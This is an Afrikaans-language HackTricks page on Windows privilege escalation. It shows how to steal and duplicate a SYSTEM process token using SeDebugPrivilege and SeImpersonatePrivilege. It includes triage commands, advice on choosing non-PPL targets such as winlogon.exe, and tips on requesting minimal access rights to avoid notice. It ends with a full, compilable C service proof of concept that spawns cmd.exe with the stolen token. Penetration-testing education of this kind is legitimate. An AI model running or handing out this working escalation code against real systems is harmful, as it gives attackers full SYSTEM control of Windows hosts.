# <span class="translation-source-anchor" id="sedebug--seimpersonate---copy-token"></span>SeDebug + SeImpersonate - Kopieer teken

{{#include ../../banners/hacktricks-training.md}}

Hierdie bladsy dek die **handmatige token-diefstal** -variant waar ’n **Hoë-integriteit** -konteks wat reeds **`SeDebugPrivilege`** en **`SeImpersonatePrivilege`** het, ’n geskikte **SYSTEM** -proses oopmaak, **sy token dupliseer** en **’n nuwe proses begin** met daardie token.

As jy net vinnig ’n `SYSTEM`-dop vanuit ’n bevoorregte administrateurproses nodig het, kyk ook na:

{{#ref}}
seimpersonate-from-high-to-system.md
{{#endref}}

As jy **nie** ’n proseshandvatselpad het nie, maar wel **`SeImpersonatePrivilege`** het, is die **benoemde pyp / Potato** -roete gewoonlik makliker:

{{#ref}}
named-pipe-client-impersonation.md
{{#endref}}

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

## <span class="translation-source-anchor" id="quick-triage"></span>Vinnige aanvanklike beoordeling

Bevestig voordat jy die tok kopieer, dat die huidige proses reeds in ’n bruikbare konteks is:

```cmd
whoami /groups | findstr /i "high mandatory"
whoami /priv | findstr /i "SeDebugPrivilege SeImpersonatePrivilege"
```

Notes:

- **`SeDebugPrivilege`** laat jou toe om baie **nie-beskermde** SYSTEM-prosesse oop te maak, selfs wanneer hul DACL jou normaalweg sou blokkeer.
- **`SeImpersonatePrivilege`** is wat **`CreateProcessWithTokenW`** daarna prakties uitvoerbaar maak.
- As die tok-kopieerpad jou net ’n swak of gefiltreerde SYSTEM-token gee, steel dit eenvoudig van ’n **ander SYSTEM-proses**.

## <span class="translation-source-anchor" id="pick-the-target-process-carefully"></span>Kies die teikenproses versigtig

Die tegniek word gewoonlik met **`lsass.exe`** gedemonstreer, maar op moderne Windows is dit dikwels die **verkeerde teiken**:

- As **LSA-beskerming / RunAsPPL** geaktiveer is, word **`lsass.exe`** beskerm, en sal ’n gewone administrateurproses met `SeDebugPrivilege` dit steeds nie kan oopmaak nie.<sup>[[2]](#references)</sup>
- Verkies **nie-PPL SYSTEM-prosesse** , soos **`winlogon.exe`**, **`wininit.exe`**, **`services.exe`**, of ’n vroeë **`svchost.exe`** -instansie.
- **Beskermde prosesse** en sommige spesiale prosesse soos **`System`** of **`csrss.exe`** is nie realistiese gebruiker-modus-teikens vir hierdie tegniek nie.
- Gebruik **Process Hacker / Process Explorer** met verhoogde regte om te bevestig dat die teikentoken werklik die voorregte het wat jy wil hê voordat jy dit dupliseer.

## <span class="translation-source-anchor" id="api-details-that-matter-in-practice"></span>API-besonderhede wat in die praktyk saak maak

Baie openbare PoC’s vra **`PROCESS_ALL_ACCESS`** en **`TOKEN_ALL_ACCESS`** aan, maar dit is onnodig opvallend. In die praktyk:

- Maak die teikenproses oop met slegs die regte wat jy nodig het (gewoonlik **`PROCESS_QUERY_INFORMATION`** of **`PROCESS_QUERY_LIMITED_INFORMATION`**).
- Maak die token oop met die regte wat nodig is om ’n proses te skep: **`TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY`**.
- Gebruik **`DuplicateTokenEx(..., TokenPrimary, ...)`** om ’n **primêre token** te skep; ’n nabootsingstoken alleen is nie genoeg om ’n nuwe proses te skep nie.
- As **`CreateProcessWithTokenW`** met **`1314`** misluk, skakel oor na **`CreateProcessAsUserW`**.
- As jy vanuit ’n **diens / Sessie 0** begin, onthou dat **`CreateProcessWithTokenW`** die kindproses in die **oproeper se sessie** hou. As jy ’n sigbare werkskermdop nodig het, gebruik **`CreateProcessAsUserW`** en skuif die token na die verlangde sessie.<sup>[[1]](#references)</sup>

’n Minimale moderne vloei lyk so:

```c
HANDLE hp = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
HANDLE hTok = NULL, hDup = NULL;
OpenProcessToken(hp, TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY, &hTok);
DuplicateTokenEx(hTok, MAXIMUM_ALLOWED, NULL,
                 SecurityImpersonation, TokenPrimary, &hDup);
CreateProcessWithTokenW(hDup, LOGON_WITH_PROFILE,
                        L"C:\\Windows\\System32\\cmd.exe",
                        NULL, 0, NULL, NULL, &si, &pi);
```

## <span class="translation-source-anchor" id="full-service-poc"></span>Volledige diens-PoC

Die volgende kode **benut die voorregte `SeDebugPrivilege` en `SeImpersonatePrivilege`** om die token van ’n **proses wat as SYSTEM loop** en met **al die tokenvoorregte** te kopieer. In hierdie geval kan die kode saamgestel en as ’n **Windows-diensbinêre lêer** gebruik word om te verifieer dat die primitief werk.<sup>[[3]](#references)</sup>

Die hoofdeel van die **kode waar die verhoging plaasvind** is binne die **`Exploit`** -funksie. Binne daardie funksie kan jy sien dat daar na **`lsass.exe`** gesoek word, dat sy **token gekopieer word**, en dat daardie token uiteindelik gebruik word om ’n nuwe **`cmd.exe`** met al die voorregte van die gekopieerde token te begin.

Op moderne gashere sal jy dikwels **`lsass.exe`** met ’n ander **nie-PPL-SYSTEM-proses** wil vervang, soos **`winlogon.exe`**, **`wininit.exe`** of **`services.exe`**.

Ander prosesse wat as SYSTEM loop en al of die meeste tokenvoorregte het, is: **`services.exe`**, **`svchost.exe`** (sommige van die eerstees), **`wininit.exe`**, **`csrss.exe`**... Onthou dat jy oor die algemeen **nie ’n token vanaf ’n beskermde proses sal kan kopieer nie**.

```c
// From https://cboard.cprogramming.com/windows-programming/106768-running-my-program-service.html
#include <windows.h>
#include <tlhelp32.h>
#include <tchar.h>
#pragma comment (lib, "advapi32")

TCHAR* serviceName = TEXT("TokenDanceSrv");
SERVICE_STATUS serviceStatus;
SERVICE_STATUS_HANDLE serviceStatusHandle = 0;
HANDLE stopServiceEvent = 0;

//This function will find the pid of a process by name
int FindTarget(const char *procname) {

	HANDLE hProcSnap;
	PROCESSENTRY32 pe32;
	int pid = 0;

	hProcSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
	if (INVALID_HANDLE_VALUE == hProcSnap) return 0;

	pe32.dwSize = sizeof(PROCESSENTRY32);

	if (!Process32First(hProcSnap, &pe32)) {
			CloseHandle(hProcSnap);
			return 0;
	}

	while (Process32Next(hProcSnap, &pe32)) {
			if (lstrcmpiA(procname, pe32.szExeFile) == 0) {
					pid = pe32.th32ProcessID;
					break;
			}
		}

	CloseHandle(hProcSnap);

	return pid;
}


int Exploit(void) {

    HANDLE hSystemToken, hSystemProcess;
	HANDLE dupSystemToken = NULL;
    HANDLE hProcess, hThread;
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
	int pid = 0;


    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    ZeroMemory(&pi, sizeof(pi));

	// open high privileged process
	if ( pid = FindTarget("lsass.exe") )
		hSystemProcess = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
	else
		return -1;

	// extract high privileged token
    if (!OpenProcessToken(hSystemProcess, TOKEN_ALL_ACCESS, &hSystemToken)) {
        CloseHandle(hSystemProcess);
        return -1;
    }

	// make a copy of a token
	DuplicateTokenEx(hSystemToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &dupSystemToken);

	// and spawn a new process with higher privs
    CreateProcessAsUserA(dupSystemToken, "C:\\windows\\system32\\cmd.exe",
						NULL, NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi);

    return 0;
}


void WINAPI ServiceControlHandler( DWORD controlCode ) {
	switch ( controlCode ) {
		case SERVICE_CONTROL_SHUTDOWN:
		case SERVICE_CONTROL_STOP:
			serviceStatus.dwCurrentState = SERVICE_STOP_PENDING;
			SetServiceStatus( serviceStatusHandle, &serviceStatus );

			SetEvent( stopServiceEvent );
			return;

		case SERVICE_CONTROL_PAUSE:
			break;

		case SERVICE_CONTROL_CONTINUE:
			break;

		case SERVICE_CONTROL_INTERROGATE:
			break;

		default:
			break;
	}
	SetServiceStatus( serviceStatusHandle, &serviceStatus );
}

void WINAPI ServiceMain( DWORD argc, TCHAR* argv[] ) {
	// initialise service status
	serviceStatus.dwServiceType = SERVICE_WIN32;
	serviceStatus.dwCurrentState = SERVICE_STOPPED;
	serviceStatus.dwControlsAccepted = 0;
	serviceStatus.dwWin32ExitCode = NO_ERROR;
	serviceStatus.dwServiceSpecificExitCode = NO_ERROR;
	serviceStatus.dwCheckPoint = 0;
	serviceStatus.dwWaitHint = 0;

	serviceStatusHandle = RegisterServiceCtrlHandler( serviceName, ServiceControlHandler );

	if ( serviceStatusHandle ) {
		// service is starting
		serviceStatus.dwCurrentState = SERVICE_START_PENDING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		// do initialisation here
		stopServiceEvent = CreateEvent( 0, FALSE, FALSE, 0 );

		// running
		serviceStatus.dwControlsAccepted |= (SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN);
		serviceStatus.dwCurrentState = SERVICE_RUNNING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		Exploit();
		WaitForSingleObject( stopServiceEvent, -1 );

		// service was stopped
		serviceStatus.dwCurrentState = SERVICE_STOP_PENDING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		// do cleanup here
		CloseHandle( stopServiceEvent );
		stopServiceEvent = 0;

		// service is now stopped
		serviceStatus.dwControlsAccepted &= ~(SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN);
		serviceStatus.dwCurrentState = SERVICE_STOPPED;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );
	}
}


void InstallService() {
	SC_HANDLE serviceControlManager = OpenSCManager( 0, 0, SC_MANAGER_CREATE_SERVICE );

	if ( serviceControlManager ) {
		TCHAR path[ _MAX_PATH + 1 ];
		if ( GetModuleFileName( 0, path, sizeof(path)/sizeof(path[0]) ) > 0 ) {
			SC_HANDLE service = CreateService( serviceControlManager,
							serviceName, serviceName,
							SERVICE_ALL_ACCESS, SERVICE_WIN32_OWN_PROCESS,
							SERVICE_AUTO_START, SERVICE_ERROR_IGNORE, path,
							0, 0, 0, 0, 0 );
			if ( service )
				CloseServiceHandle( service );
		}
		CloseServiceHandle( serviceControlManager );
	}
}

void UninstallService() {
	SC_HANDLE serviceControlManager = OpenSCManager( 0, 0, SC_MANAGER_CONNECT );

	if ( serviceControlManager ) {
		SC_HANDLE service = OpenService( serviceControlManager,
			serviceName, SERVICE_QUERY_STATUS | DELETE );
		if ( service ) {
			SERVICE_STATUS serviceStatus;
			if ( QueryServiceStatus( service, &serviceStatus ) ) {
				if ( serviceStatus.dwCurrentState == SERVICE_STOPPED )
					DeleteService( service );
			}
			CloseServiceHandle( service );
		}
		CloseServiceHandle( serviceControlManager );
	}
}

int _tmain( int argc, TCHAR* argv[] )
{
	if ( argc > 1 && lstrcmpi( argv[1], TEXT("install") ) == 0 ) {
		InstallService();
	}
	else if ( argc > 1 && lstrcmpi( argv[1], TEXT("uninstall") ) == 0 ) {
		UninstallService();
	}
	else  {
		SERVICE_TABLE_ENTRY serviceTable[] = {
			{ serviceName, ServiceMain },
			{ 0, 0 }
		};

		StartServiceCtrlDispatcher( serviceTable );
	}

	return 0;
}
```

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [CreateProcessWithTokenW-funksie (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw)
- [2] [Stel bygevoegde LSA-beskerming op (Microsoft Learn)](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/configuring-additional-lsa-protection)
- [3] [Laat my program as ’n diens loop (cboard.cprogramming.com) – Windows-diensraamwerk wat deur die PoC gebruik word](https://cboard.cprogramming.com/windows-programming/106768-running-my-program-service.html)

{{#include ../../banners/hacktricks-training.md}}
